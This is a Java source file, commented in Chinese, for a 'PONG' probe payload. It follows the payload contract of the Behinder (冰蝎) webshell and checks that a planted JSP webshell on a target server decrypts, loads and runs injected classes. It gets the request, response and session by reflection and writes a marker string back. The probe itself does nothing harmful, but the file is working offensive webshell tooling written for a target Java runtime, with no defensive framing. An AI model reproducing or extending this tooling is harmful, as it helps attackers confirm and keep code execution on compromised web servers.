/**
 * PONG 探针 payload：镜像冰蝎官方 payload 契约（equals(pageContext) → 反射取上下文 → 输出流写回），
 * 但写明文 PONG_JSP，用于验证 shell 的 解密→defineClass→newInstance→equals 全链路。
 * 纯反射实现，编译无 servlet 依赖；--release 8 匹配目标 JRE。
 */
public class Pong extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        try {
            this.fillContext(obj);
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{"PONG_JSP".getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"PONG_ERR:" + e.toString()});
            } catch (Exception e2) {
            }
        }
        return true;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
